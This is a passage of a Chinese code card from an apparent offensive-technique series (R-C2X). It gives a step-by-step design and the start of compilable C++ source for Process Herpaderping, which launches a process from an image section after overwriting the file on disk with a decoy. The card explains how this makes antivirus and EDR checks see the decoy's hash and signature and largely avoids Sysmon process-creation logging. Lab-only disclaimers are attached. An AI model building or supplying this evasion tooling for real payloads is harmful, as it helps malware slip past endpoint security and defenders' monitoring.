# Process Herpaderping（R-C2X-23）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（AMD64） ｜ 依赖与版本：Windows SDK 10.0.22621、MSVC 19.3x、`kernel32.lib`、`ntdll.dll`（运行时 `GetProcAddress` 解析） ｜ 前提与权限：仅已授权隔离靶场或自有测试虚拟机；由本卡创建临时映像文件与子进程，禁止对系统目录、PPL/受保护进程或第三方程序操作；`<PAYLOAD_PE>` 为自备无害 AMD64 PE32+ 测试程序，`<DECOY_FILE>` 为自备非 PE 诱饵文件 ｜ 动作：CreateFile → 写 PE → NtCreateSection(SEC_IMAGE) → 关闭文件句柄 → 以 FILE_SHARE_* 重新打开文件并覆写为诱饵内容 → NtCreateProcessEx(Section) → 构造进程参数与 NtCreateThreadEx → 等待与清理 ｜ 占位符：`<PAYLOAD_PE>`、`<DECOY_FILE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 R-C2X-23 的完整可编译 C++17 单文件实现，源文件保存为 `ProcessHerpaderping.cpp`（UTF-8 无 BOM）。程序按清单规定的调用链演示「进程映像与磁盘文件内容不一致」：把自备无害测试 PE 写入临时映像文件 → 用该文件建立 `SEC_IMAGE` Section → 关闭写句柄 → 以共享读/写/删除权限重新打开同一路径并把磁盘内容覆写为 `<DECOY_FILE>` → 由已建立的 Section 调用 `NtCreateProcessEx` 创建进程 → 在新进程写入最小 `RTL_USER_PROCESS_PARAMETERS` 并调用 `NtCreateThreadEx` 从 PE 入口启动 → 等待子进程退出并清理临时文件。程序不接触既存进程，不打开 `<TARGET_PID>`，不写注册表、不创建服务、不建立网络连接、不绕过 EDR。

`<PAYLOAD_PE>` 只作只读输入：程序在其同目录生成 `<PAYLOAD_PE>.herp.tmp` 作为瞬时映像文件，实际被写入 PE、建立 Section、再被诱饵覆写和最终删除的都是这个临时副本，原 `<PAYLOAD_PE>` 不被改写。`<DECOY_FILE>` 是操作者自备的非 PE 无害文件（例如纯文本标记文件），程序校验其首字节不是 `MZ`，避免误把第二个可执行文件当诱饵。两份文件都须位于非系统目录、非 Program Files 的靶场目录；临时副本若已存在，程序直接拒绝，不覆盖既有文件。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：四层优先级为 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏`，`stderr` 输出 JSON Lines，退出码 0–4，错误短码取 D02 第 5.2 节。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节，注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡使用 D02 已登记的 `<PAYLOAD_PE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>`，以及清单指定的 `<DECOY_FILE>`；`<DECOY_FILE>` 尚未登记进 D02 第 2 节固定占位符表，其注入字段按同一规则推导（`--decoy` / `CSKF_DECOY_FILE` / `decoy_file` / `CSKF_DECOY_FILE_DEFAULT`），待维护者合并时登记，本卡不修改 D02。

安全与输入条件：

- 全部过程在已授权隔离靶场完成，建议先在虚拟机快照上验证。自备 `<PAYLOAD_PE>` 应是自身编译的最小 AMD64 控制台测试 EXE（只写退出码、无导入表、无 CLR 头、无 TLS 回调），`<DECOY_FILE>` 是不含可执行内容的文本文件；本卡不提供任何 PE 或诱饵二进制，也不提交编译产物。
- 本程序、`NtCreateProcessEx` 创建的子进程与 `<PAYLOAD_PE>` 均为 PE32+ / `IMAGE_FILE_MACHINE_AMD64`（`0x8664`），可选头 `Magic = 0x20B`。32 位、WOW64、DLL 与托管程序集不在本卡范围，校验阶段退出 3（`E_VERIFY`）。
- 由 Section 直接创建进程并调用入口，不经过 `ntdll!LdrpInitializeProcess`：不解析导入表、不构造 IAT、不执行重定位与 TLS 回调。因此 `<PAYLOAD_PE>` 必须无导入目录、无延迟导入、无 CLR 头；程序还要求 `NtCreateProcessEx` 映射得到的 `PEB.ImageBaseAddress` 与 `<PAYLOAD_PE>` 可选头 `ImageBase` 一致，否则退出 3（`E_VERIFY`），不做跨基址重定位。
- 正式运行时 `<PAYLOAD_PE>` 与 `<DECOY_FILE>` 至少有一处来自命令行、环境变量或 JSON；只靠编译期宏占位符默认值退出 1（`E_ARG`）。`--selftest` 只做配置合并、路径护栏与两份文件的离线校验，不写文件、不调用任何 NT API。
- 本卡只做静态撰写与核对：未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件；证据状态为「文档核对」，不写成靶场实测。

### 调用链关键约定与易错点

1. **先写 PE 再建 `SEC_IMAGE` Section**：临时文件用 `CreateFileW(..., GENERIC_READ | GENERIC_WRITE | DELETE, FILE_SHARE_READ, ..., CREATE_NEW, ...)` 创建，写入 `<PAYLOAD_PE>` 全部字节后 `FlushFileBuffers`，再调用 `NtCreateSection(hSection, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_READONLY, SEC_IMAGE, hFile)`。`SEC_IMAGE`（`0x01000000`）要求文件句柄具备读权限且磁盘内容为合法 PE，内核在此解析 DOS/NT 头并创建映像控制区；PE 非法返回 `STATUS_INVALID_IMAGE_FORMAT`（`0xC000007B`），句柄权限不足返回 `STATUS_ACCESS_DENIED`（`0xC0000022`）。用 `NtQuerySection(hSection, SectionImageInformation = 1, ...)` 读取偏移 `+0x00` 的 `TransferAddress`（入口 RVA），与本地 PE 头的 `AddressOfEntryPoint` 交叉核对；该结构其余字段随 Windows 版本变化，本卡只依赖偏移 0 并传入 128 字节缓冲以满足长度检查（缓冲不足返回 `STATUS_INFO_LENGTH_MISMATCH`，`0xC0000004`）。
2. **必须先关闭写句柄，再重开覆写**：`NtCreateSection` 成功后调用 `CloseHandle(hFile)`。Section 对象持有指向底层文件对象的独立引用，关闭文件句柄不会使 Section 失效；但若不关闭首次打开时仅允许 `FILE_SHARE_READ` 的写句柄，随后以 `GENERIC_WRITE` 重新打开必然触发 `ERROR_SHARING_VIOLATION`（32）。这一步是调用链顺序依赖，不能与 Section 创建对调。
3. **重开时的共享标志与覆写内容**：重开使用 `CreateFileW(target, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, nullptr, TRUNCATE_EXISTING, ...)`。`FILE_SHARE_READ | FILE_SHARE_WRITE` 允许内核映像 Section 与杀软扫描器继续访问同一文件对象，`FILE_SHARE_DELETE` 允许删除或重命名；`TRUNCATE_EXISTING` 先把长度置零再写入 `<DECOY_FILE>` 字节，完成后 `FlushFileBuffers` 并关闭句柄，随后另开只读句柄回读核对长度与 FNV-1a 校验值（仅用于本地一致性比对，不是密码学摘要）。
4. **为什么系统回调在进程创建时读磁盘看到的是诱饵内容**：本卡在 `NtCreateProcessEx` 之前就完成了覆写，因此进程创建通知触发的那一刻，磁盘路径上的字节已经是 `<DECOY_FILE>`。回调若按映像路径读取磁盘文件做哈希或 Authenticode 校验，得到的哈希与签名状态对应诱饵；而 `NtCreateProcessEx` 使用已持有的 `SectionHandle` 映射映像，映射来源是 Section 建立时对应的 PE 图像，不重新从磁盘解析 PE。这就是「磁盘文件与执行映像不一致」的核心。上游同类实现也有在 `NtCreateProcessEx` 之后、`NtCreateThreadEx` 之前覆写的变体，针对的是「只在进程创建回调里读一次磁盘」的假设；本卡按清单采用更早的覆写位置，对进程创建时的磁盘扫描同样成立。
5. **Section 与文件映射的共享/一致性边界**：`SEC_IMAGE` Section 的映像控制区与文件数据缓存共享底层文件对象。写入 PE 时 `FlushFileBuffers` 保证 Section 建立前缓存内容完整；重开覆写后磁盘与数据缓存被替换，但已实例化的映像页（按需求从原 PE 内容 fault-in 的 `MEM_IMAGE` 页）不必随之改变。NTFS 在存在活动映射页时可能对重叠区间返回 `ERROR_USER_MAPPED_FILE`（1224）；上游做法是用定长 pattern 分块覆盖或改写到未映射区间来规避，本卡选择明确报错并按失败分支清理，不静默产生半覆写文件。缓存同步与时序窗口随 NTFS、Filter Driver 与杀软扫描状态变化，属未实测分支（写卡时回填）。
6. **`NtCreateProcessEx` 参数与 Section 映射基址**：函数签名为 9 个参数 `(ProcessHandle, DesiredAccess, ObjectAttributes, ParentProcess, Flags, SectionHandle, DebugPort, ExceptionPort, InheritObjectTable)`。本卡传 `PROCESS_ALL_ACCESS`、`ObjectAttributes = nullptr`、`ParentProcess = GetCurrentProcess()`（伪句柄 `-1`）、`Flags = 0`、`SectionHandle = hSection`、`DebugPort = ExceptionPort = nullptr`、`InheritObjectTable = FALSE`。它不走 Win32 `CreateProcessW`，因此 Sysmon 1/4688 通常不会为子进程生成记录（实际以靶场采集为准）。随后用 `NtQueryInformationProcess(ProcessBasicInformation = 0)` 取 `PebBaseAddress`，以 `NtReadVirtualMemory` 读 `PEB+0x10` 的 `ImageBaseAddress` 并与 PE 首选 `ImageBase` 比对；一致才继续，因为程序不会补做重定位。
7. **进程参数与 `NtCreateThreadEx` 入口**：在子进程用 `NtAllocateVirtualMemory` 分配一块 `PAGE_READWRITE` 区域，写入最小 `RTL_USER_PROCESS_PARAMETERS`（x64 前缀 0x88 字节，总长 0x390，`ImagePathName`/`CommandLine`/`CurrentDirectoryPath` 指向同块内的 UTF-16 字符串），再以 `NtWriteVirtualMemory` 把该地址写入子进程 `PEB+0x20`（`ProcessParameters`）。随后 `NtCreateThreadEx(ThreadHandle, THREAD_ALL_ACCESS, nullptr, hProcess, StartRoutine, Argument, CreateSuspended = FALSE, 0, 0, 0, nullptr)`：`StartRoutine = ImageBase + AddressOfEntryPoint`，`Argument = 远端参数块地址`。进程首线程由内核以 `ntdll!RtlUserThreadStart` 启动，并把 `StartRoutine`/`Argument` 作为入口调用参数传入，因此测试 EXE 的 CRT 启动能拿到有效的 `PEB.ProcessParameters`。`Environment` 留空，要求测试 PE 不依赖环境变量；`lpBytesBuffer` 传 `nullptr`（Windows 8 及以上），旧系统需传 64 字节缓冲。
8. **与 Ghosting / Doppelganging 的差别**：Process Ghosting（R-C2X-21）先把文件置为删除挂起（`NtSetInformationFile(FileDispositionInformation)`），写 PE、建 Section、关闭句柄后文件被删除，磁盘上「没有文件」；Process Doppelganging（R-C2X-22）在 TxF 事务中写 PE、建 Section 后回滚事务，PE 从未提交到磁盘；Process Herpaderping（本卡）不删除文件、不使用事务，而是让文件留在磁盘上并被覆写成无害诱饵，靠「Section 映像 ≠ 磁盘内容」制造误判。三者都使用 `NtCreateProcessEx(Section)`，区别在于磁盘文件的最终形态与所依赖的文件系统语义。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<PAYLOAD_PE>` | path，默认 `./payload/demo.exe`；PE32+/AMD64，≤64 MiB；不提交二进制 | `payload_pe` | `CSKF_PAYLOAD_PE` | `CSKF_PAYLOAD_PE_DEFAULT` | `--payload` | 只读的自备无害测试 PE，程序在同目录生成 `.herp.tmp` 临时副本供写入与覆写 |
| `<DECOY_FILE>` | path，本卡新增（待登记 D02）；建议默认 `./payload/decoy.txt`；非 PE，1 B–64 MiB；不提交二进制 | `decoy_file` | `CSKF_DECOY_FILE` | `CSKF_DECOY_FILE_DEFAULT` | `--decoy` | 覆盖临时映像文件的自备无害诱饵内容；首字节不得为 `MZ` |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤级别 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有的程序选项（不是 D02 占位符）：`--wait-ms 100..600000`（默认 `5000`，只从命令行读取）、`--selftest`（只校验配置合并、路径护栏、PE 头与诱饵内容并输出样例日志，不写文件、不调用 NT API）、`--help`（打印用法退出 0）。四层合并顺序固定为命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期宏；命令行已设定的字段不被下层覆盖。JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8 或超 1 MiB 退出 3（`E_JSON`）；JSON 字段类型不符退出 3（`E_VERIFY`）；未知字段计一次 `WARN`，不打印字段名与值。

隔离靶场用的 `cskf.json` 示例（仅本卡字段）：

```json
{
  "payload_pe": "./payload/demo.exe",
  "decoy_file": "./payload/decoy.txt",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；两份文件换成操作者自备无害文件，测试后删除临时副本、配置与日志，不提交入库；非 ASCII 路径建议经此 JSON 提供（Windows 下 `main(int, char**)` 的命令行与环境变量按 ANSI 代码页传入）。
检测/噪声：读取配置本身不产生目标侧改动；`stderr` 的 `config.loaded` 只记规范化路径与日志级别，不记文件内容或哈希原文。

环境变量示例（只在隔离靶场当前会话临时设置，不写入用户级或系统级）：PowerShell `$env:CSKF_PAYLOAD_PE='C:\CSKF\lab\demo.exe'; $env:CSKF_DECOY_FILE='C:\CSKF\lab\decoy.txt'; $env:CSKF_LOG_LEVEL='DEBUG'`，Bash `export CSKF_PAYLOAD_PE='C:\CSKF\lab\demo.exe' CSKF_DECOY_FILE='C:\CSKF\lab\decoy.txt' CSKF_LOG_LEVEL=DEBUG`；编译宏示例 `cl ... /DCSKF_PAYLOAD_PE_DEFAULT=\"C:\\CSKF\\lab\\demo.exe\" /DCSKF_DECOY_FILE_DEFAULT=\"C:\\CSKF\\lab\\decoy.txt\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\"`（Bash 下单引号包住含双引号的宏值）。优先级示例：`--decoy d2.txt` 覆盖 `CSKF_DECOY_FILE=d1.txt`，后者覆盖 JSON 的 `decoy_file` 与宏默认值；`--selftest` 可在不写文件、不调用 NT API 的前提下确认最终取值。

`stderr` 日志字段按 D02 第 4 节，每行一个完整 JSON 对象、UTF-8 无 BOM、行尾 `\n`、单条 ≤4 KiB：固定字段 `ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `herpaderp`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`（短码加简短原因）、`bytes`（本次读写字节数）、`duration_ms`（非负整数，不适用时省略）。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`pe.payload`、`decoy.checked`、`api.resolved`、`pe.written`、`section.created`、`file.closed`、`decoy.overwritten`、`decoy.verified`、`process.created`、`peb.read`、`params.ready`、`thread.created`、`process.exited`、`terminate.ok`、`cleanup.target_deleted`、`cleanup.warn`。

一条虚构的成功流程日志示例（时间戳、路径与字节数均为示意值，不是实测输出；实际日志中反斜杠按 JSON 转义为 `\\`）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"herpaderp","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: payload=C:\\CSKF\\lab\\demo.exe decoy=C:\\CSKF\\lab\\decoy.txt wait_ms=5000 log_level=INFO selftest=0"}
{"ts":"2026-12-22T08:00:00.128Z","level":"INFO","component":"herpaderp","event":"pe.payload","session_id":"","task_id":"","rc":0,"msg":"payload PE32+ AMD64 verified: size_of_image=0x10000 sections=4 entry_rva=0x1000"}
{"ts":"2026-12-22T08:00:00.134Z","level":"INFO","component":"herpaderp","event":"section.created","session_id":"","task_id":"","rc":0,"msg":"SEC_IMAGE section created: transfer_rva=0x1000"}
{"ts":"2026-12-22T08:00:00.139Z","level":"INFO","component":"herpaderp","event":"decoy.overwritten","session_id":"","task_id":"","rc":0,"msg":"target overwritten with decoy: win32=0","bytes":16}
{"ts":"2026-12-22T08:00:00.145Z","level":"INFO","component":"herpaderp","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"NtCreateThreadEx ok: entry=0x140001000 suspended=0"}
{"ts":"2026-12-22T08:00:00.210Z","level":"INFO","component":"herpaderp","event":"process.exited","session_id":"","task_id":"","rc":0,"msg":"child exited: exit_code=0"}
```
条件：日志中的路径与字节数只用于说明字段含义；`stderr` 重定向到文件时只保留在当前用户可读写的隔离目录，测试后删除。
检测/噪声：日志只含路径、PE 元信息、诱饵前 8 字节十六进制、长度、本地 FNV-1a 校验值、NTSTATUS、Win32 错误码与退出码；不写 PE 或诱饵完整内容，不写哈希原文与任何凭据，按 D02 第 4.3 节脱敏。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessHerpaderping.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `ProcessHerpaderping.exe`，编译产物不提交）。

## 代码单元

源码按职责分为 16 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 ProcessHerpaderping.cpp。

### 1. 文件头、编译期默认值、PEB/参数布局与 ntdll 导出原型

本段给出 ProcessHerpaderping.cpp 的编译前提、头文件、四个编译期占位符默认宏，以及后续各段共用的 NTSTATUS 常量、x64 PBI/RTL_USER_PROCESS_PARAMETERS 布局常量和九个 ntdll 导出函数指针类型。它不执行任何系统调用，只提供编译期布局与默认值；四个宏仅在命令行、环境变量与 JSON 都未提供时兜底，正式运行会被 merge_config 判定为未显式设置并退出 1。

```cpp
// ProcessHerpaderping.cpp 第 1/16 段：文件头、编译期默认值、PEB/参数布局与 ntdll 导出原型
// Process Herpaderping（R-C2X-23）— 自备无害 AMD64 PE32+ 测试文件与非 PE 诱饵，仅隔离靶场。
// 依赖 Windows SDK 10.0.22621 / MSVC 19.3x / kernel32.lib；ntdll 导出运行时解析。
// 编译：cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessHerpaderping.cpp kernel32.lib
// 头文件分三组：windows.h/winnt.h 提供 Win32 API 与 IMAGE_* PE 结构定义；标准库分别提供算法/时钟/定宽整数/格式化日志/环境变量/字节比较/时间/宽字符/文件读取/字段表/字符串与字节向量。
#include <windows.h>
#include <winnt.h>
#include <algorithm>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwchar>
#include <fstream>
#include <iterator>
#include <map>
#include <string>
#include <vector>
// 四个默认宏对应 D02 占位符 <PAYLOAD_PE>、<DECOY_FILE>、<LOG_LEVEL>、<CONFIG_FILE>；
// 可在编译命令行用 /DCSKF_*_DEFAULT=... 覆盖，未覆盖时下列值仅用于编译通过，正式运行须显式提供 payload 与 decoy。
// 编译期默认值只是 D02 占位符；正式运行须由命令行 / CSKF_* 环境变量 / JSON 显式提供。
#ifndef CSKF_PAYLOAD_PE_DEFAULT
#define CSKF_PAYLOAD_PE_DEFAULT "./payload/demo.exe"
#endif
#ifndef CSKF_DECOY_FILE_DEFAULT
#define CSKF_DECOY_FILE_DEFAULT "./payload/decoy.txt"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
// 匿名命名空间：内部链接，避免污染全局符号；所有实现仅本翻译单元可见。
namespace {
// NTSTATUS 为 32 位有符号 LONG，0 表示 STATUS_SUCCESS，最高位为 1 的负数表示失败。
using NTSTATUS = LONG; // 32 位有符号；0 为 STATUS_SUCCESS，负数表示失败
// 六个 NTSTATUS 常量：INFO_LENGTH_MISMATCH 表示缓冲区长度不足，INVALID_HANDLE 归权限类失败，
// INVALID_PARAMETER 为保留对照码，ACCESS_DENIED 归 E_PERM(4)，INVALID_IMAGE_FORMAT 对应 SEC_IMAGE 解析 PE 失败。
constexpr NTSTATUS kOk = 0x00000000L, kInfoLenMismatch = static_cast<NTSTATUS>(0xC0000004L),
    kInvalidHandle = static_cast<NTSTATUS>(0xC0000008L), kInvalidParam = static_cast<NTSTATUS>(0xC000000DL),
    kAccessDenied = static_cast<NTSTATUS>(0xC0000022L), kInvalidImageFormat = static_cast<NTSTATUS>(0xC000007BL);
// 两个信息类常量：ProcessBasicInformation=0 用于取 PEB，SectionImageInformation=1 用于读 TransferAddress。
constexpr ULONG kProcessBasicInformation = 0, kSectionImageInformation = 1;
// ERROR_USER_MAPPED_FILE：NTFS 在存在活动映像页时拒绝原地覆写的错误码，按确定性失败处理。
constexpr DWORD kErrorUserMappedFile = 1224L; // ERROR_USER_MAPPED_FILE
// kMaxFileBytes=64 MiB 来自 D02 文件大小上限；kMaxPathChars=260 与 kMaxConfigBytes=1 MiB 分别约束路径与配置文件长度。
constexpr uint64_t kMaxFileBytes = 64ULL * 1024 * 1024; // D02 文件大小上限
constexpr size_t kMaxPathChars = 260, kMaxConfigBytes = 1024 * 1024;
// x64 PBI（sizeof=0x30，PebBaseAddress +0x08）；x64 PEB：ImageBaseAddress +0x10、ProcessParameters +0x20。
// x64 PBI 与进程参数前缀按 8 字节对齐并压栈保存原对齐，使字段偏移与 x64 ABI 一致；弹栈后恢复。
#pragma pack(push, 8)
// MyPbi：NtQueryInformationProcess(ProcessBasicInformation) 的 x64 布局，本程序只读取 +0x08 的 PebBaseAddress，不整体回写。
struct MyPbi {
    NTSTATUS ExitStatus; PVOID PebBaseAddress; ULONG_PTR AffinityMask;
    LONG BasePriority; ULONG_PTR UniqueProcessId; ULONG_PTR InheritedFromUniqueProcessId;
};
// MyProcParams：SDK winnt.h 未提供的 RTL_USER_PROCESS_PARAMETERS 前 0x88 字节布局，供子进程参数块填充；
// 包含 CurrentDirectoryPath/ImagePathName/CommandLine 三个 UNICODE_STRING 与 Environment 字段。
// x64 RTL_USER_PROCESS_PARAMETERS 前 0x88 字节（SDK winnt.h 不含 WDK 的该结构）。
struct MyProcParams {
    ULONG MaximumLength, Length, Flags, DebugFlags;
    HANDLE ConsoleHandle; ULONG ConsoleFlags;
    HANDLE StandardInput, StandardOutput, StandardError;
    UNICODE_STRING CurrentDirectoryPath; HANDLE CurrentDirectoryHandle;
    UNICODE_STRING DllPath, ImagePathName, CommandLine;
    PVOID Environment;
};
#pragma pack(pop)
// 编译期断言：结构体因对齐或字段变化偏离 x64 预期大小时直接编译失败。
static_assert(sizeof(MyPbi) == 0x30, "x64 PBI layout");
static_assert(sizeof(MyProcParams) == 0x88, "x64 process parameters prefix");
// PEB 偏移：ImageBaseAddress 在 +0x10、ProcessParameters 在 +0x20；kParamsSize=0x390 为进程参数块常见固定长度，其余字段零填充。
constexpr SIZE_T kPebImageBaseOffsetX64 = 0x10, kPebProcessParamsOffsetX64 = 0x20;
constexpr SIZE_T kParamsSize = 0x390; // 进程参数块常见固定长度，其余字段零填充
// ntdll 导出运行时解析，避免链接 ntdll.lib 或依赖未公开导入库。
// 九个 ntdll 导出原型按 WDK 声明，函数指针由 resolve_nt 运行时填充；任一为空即由调用方按 E_INTERNAL(2) 退出。
using FnCreateSection = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES,
                                         PLARGE_INTEGER, ULONG, ULONG, HANDLE);
// NtCreateSection/NtQuerySection：建立 SEC_IMAGE 映像节并读取 TransferAddress，缓冲不足返回 0xC0000004。
using FnQuerySection = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, SIZE_T, PSIZE_T);
// NtCreateProcessEx/NtQueryInformationProcess：由 Section 直接创建进程并取 PBI，不经 Win32 CreateProcessW。
using FnCreateProcessEx = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES,
                                           HANDLE, ULONG, HANDLE, HANDLE, HANDLE, BOOLEAN);
using FnQueryInfo = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
// NtReadVirtualMemory/NtWriteVirtualMemory 与 NtAllocateVirtualMemory/NtFreeVirtualMemory：读写子进程内存与托管远端参数页。
using FnReadMem = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using FnWriteMem = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using FnAllocMem = NTSTATUS(NTAPI*)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
using FnFreeMem = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG);
// NtCreateThreadEx：以映像入口与参数块地址启动子进程首线程。
using FnCreateThreadEx = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, HANDLE,
                                          PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
// NtApi 汇总九个函数指针；全部非空才算解析成功，避免链接 ntdll.lib 或未公开导入库。
struct NtApi {
    FnCreateSection create_section = nullptr; FnQuerySection query_section = nullptr;
    FnCreateProcessEx create_process_ex = nullptr; FnQueryInfo query = nullptr;
    FnReadMem read = nullptr; FnWriteMem write = nullptr;
    FnAllocMem alloc = nullptr; FnFreeMem free = nullptr;
    FnCreateThreadEx create_thread_ex = nullptr;
};
```
条件：见卡头前提；本段另需按 C++17 与 Windows SDK 10.0.22621 以 MSVC x64 编译，可在 cl 命令行用 /DCSKF_*_DEFAULT=... 覆盖四个默认宏，默认值只作隔离靶场占位符。
检测/噪声：无独立行为，随主流程（run_herpaderp）触发；本段只有编译期声明与宏，运行时不产生文件、进程或网络事件。

### 2. JSON Lines 日志与错误码格式化

本段实现 stderr 上的 JSON Lines 输出与错误文本工具：按 g_log_level 过滤日志，把 msg/err 转义后拼成 D02 第 4 节字段（component 固定 herpaderp），并用 hex64、win_err、nt_err、nt_rc 统一数值格式与 NTSTATUS 退出码归类。输入是各阶段事件名、级别、结果码与消息，输出为单行 JSON 对象；级别非法时 level_value 返回 -1，配置阶段据此报 E_ARG。

```cpp
// ProcessHerpaderping.cpp 第 2/16 段：JSON Lines 日志与错误码格式化
// ---------- 日志（D02 第 4 节：stderr 上的 JSON Lines） ----------
// g_log_level：全局日志过滤阈值，0=DEBUG、1=INFO、2=WARN、3=ERROR；初始 INFO，merge_config 成功解析 <LOG_LEVEL> 后覆盖。
int g_log_level = 1; // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
// level_value：把级别名字符串转换为 0..3 的比较值；输入 lv 为配置值或日志调用常量，
// 未知级别返回 -1，merge_config 据此报 E_ARG，emit_log 据此丢弃非法级别日志。
int level_value(const char* lv) {
    const char* names[] = {"DEBUG", "INFO", "WARN", "ERROR"};
// 遍历四个级别名，返回首次匹配的下标；都不匹配返回 -1。
    for (int i = 0; i < 4; ++i) if (!std::strcmp(lv, names[i])) return i;
    return -1;
}
// json_escape：按 RFC 8259 把 msg/err 转义为 JSON 字符串内容（不含外层引号），
// 按无符号字节遍历，其他字节含 UTF-8 多字节序列原样保留；不抛异常，调用方不单独检查结果。
std::string json_escape(const std::string& s) {
// 预留 16 字节余量，减少逐字节追加时的重分配。
    std::string o; o.reserve(s.size() + 16);
    for (unsigned char c : s) {
// 双引号与反斜杠前置反斜杠；C0 控制字符按 \u00xx 转义；其余可打印字节直接写入。
        if (c == '"' || c == '\\') { o += '\\'; o += static_cast<char>(c); }
        else if (c == '\n') o += "\\n"; else if (c == '\r') o += "\\r"; else if (c == '\t') o += "\\t";
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); o += b; }
        else o += static_cast<char>(c);
    }
    return o;
}
// utc_now_ms：生成 RFC 3339 UTC 毫秒时间戳 YYYY-MM-DDTHH:MM:SS.mmmZ，输入为系统时钟，固定 UTC 不使用本地时区。
std::string utc_now_ms() {
// 取系统时钟当前时刻并计算秒内毫秒余数（0..999）。
    auto now = std::chrono::system_clock::now();
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()) % 1000;
// 转换为 time_t 后用 gmtime_s 填充 UTC 结构体；该平台入参有效，失败概率极低不设回退。
    std::time_t t = std::chrono::system_clock::to_time_t(now);
    std::tm utc{}; gmtime_s(&utc, &t); // MSVC CRT：UTC，不使用本地时区
// 按固定格式拼装：年份 +1900、月份 +1，毫秒按三位补零。
    char b[64];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday, utc.tm_hour,
                  utc.tm_min, utc.tm_sec, static_cast<long long>(ms.count()));
// 返回格式化后的时间戳字符串。
    return b;
}
// emit_log：按 D02 第 4 节向 stderr 输出一行 JSON Lines；输入 level/event/rc/msg 与可选 err/bytes，无返回值。
// 失败分支：级别低于 g_log_level 时不输出；stderr 写失败不改变流程与退出码。
void emit_log(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1) {
// 级别过滤：级别数值小于全局阈值时直接返回。
    if (level_value(level) < g_log_level) return;
// 按固定字段顺序拼装 ts、level、component=herpaderp、event、空 session_id/task_id、rc 与转义后的 msg。
    std::string line = "{\"ts\":\"" + utc_now_ms() + "\",\"level\":\"" + level +
        "\",\"component\":\"herpaderp\",\"event\":\"" + event + "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" +
        std::to_string(rc) + ",\"msg\":\"" + json_escape(msg) + "\"";
// 可选 err：非空才追加并做 JSON 转义。
    if (!err.empty()) line += ",\"err\":\"" + json_escape(err) + "\"";
// 可选 bytes：非负才追加，-1 表示本次不写字节数。
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
